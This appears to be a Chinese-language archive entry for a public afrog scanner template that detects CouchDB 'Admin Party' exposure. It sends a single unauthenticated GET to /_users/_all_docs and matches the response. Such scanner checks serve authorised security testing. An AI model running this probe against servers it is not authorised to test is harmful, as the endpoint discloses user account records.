---
title: 'couchdb-admin-party: CouchDB Admin Party'
cve: ''
severity: 高危
type: ''
vendor: apache
product: CouchDB Admin Party
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/couchdb-admin-party.yaml
biupoc_url: https://poc.biu.life/ti/nVsABL2wKjsSTe1KfwkgPcDV4sWs3Pm0diTdVo9dCd_4YFYYIbONnRFydRg-4QEFKU5urUUhEJv-
references:
- https://guide.couchdb.org/draft/security.html
- https://docs.couchdb.org/en/stable/intro/security.html
- https://neighbourhood.ie/blog/2024/07/24/why-does-couchdb-require-an-admin-account-to-start
- https://stackoverflow.com/questions/8360737/going-back-to-admin-party
- https://github.com/apache/couchdb-docker/issues/253
- https://dotnetcodr.com/2017/06/30/introduction-to-couchdb-with-net-part-21-starting-with-security/
- https://php-on-couch.readthedocs.io/en/latest/api/couch-admin.html
- https://akrabat.com/use-curl-to-create-a-couchdb-admin-user/
- https://spin.atomicobject.com/authentication-and-couchdb/
- https://blog.couchdb.org/2020/02/26/the-road-to-couchdb-3-0-security/
---

# couchdb-admin-party: CouchDB Admin Party

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nVsABL2wKjsSTe1KfwkgPcDV4sWs3Pm0diTdVo9dCd_4YFYYIbONnRFydRg-4QEFKU5urUUhEJv-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CouchDB Admin Party
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Requests made against CouchDB are done in the context of an admin user.

## PoC

```yaml
id: couchdb-admin-party

info:
  name: CouchDB Admin Party
  author: organiccrap
  severity: high
  verified: false
  description: |-
    Requests made against CouchDB are done in the context of an admin user.
  tags: couchdb,admin,party
  created: 2024/04/04

rules:
  r0:
    request:
      method: GET
      path: /_users/_all_docs
    expression: response.body.bcontains(b'total_rows') && response.body.bcontains(b'offset') && response.headers["server"].icontains("CouchDB/")
expression: r0()
```

独立文件：[`pocs/2025/2025_couchdb-admin-party-couchdb-admin-party.yaml`](../../pocs/2025/2025_couchdb-admin-party-couchdb-admin-party.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/couchdb-admin-party.yaml
- https://guide.couchdb.org/draft/security.html
- https://docs.couchdb.org/en/stable/intro/security.html
- https://neighbourhood.ie/blog/2024/07/24/why-does-couchdb-require-an-admin-account-to-start
- https://stackoverflow.com/questions/8360737/going-back-to-admin-party
- https://github.com/apache/couchdb-docker/issues/253
- https://dotnetcodr.com/2017/06/30/introduction-to-couchdb-with-net-part-21-starting-with-security/
- https://php-on-couch.readthedocs.io/en/latest/api/couch-admin.html
- https://akrabat.com/use-curl-to-create-a-couchdb-admin-user/
- https://spin.atomicobject.com/authentication-and-couchdb/
- https://blog.couchdb.org/2020/02/26/the-road-to-couchdb-3-0-security/
